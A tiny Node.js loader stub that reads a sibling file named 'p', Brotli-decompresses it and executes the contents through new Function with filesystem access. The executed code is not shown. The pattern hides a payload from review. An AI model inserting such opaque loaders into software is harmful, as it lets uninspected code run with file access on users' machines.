import{
brotliDecompressSync as D
}from'node:zlib';
import*as F from'node:fs';
const u=new URL('p',import.meta.url);
const s=D(F.readFileSync(u));
new Function('F',s+'')(F)
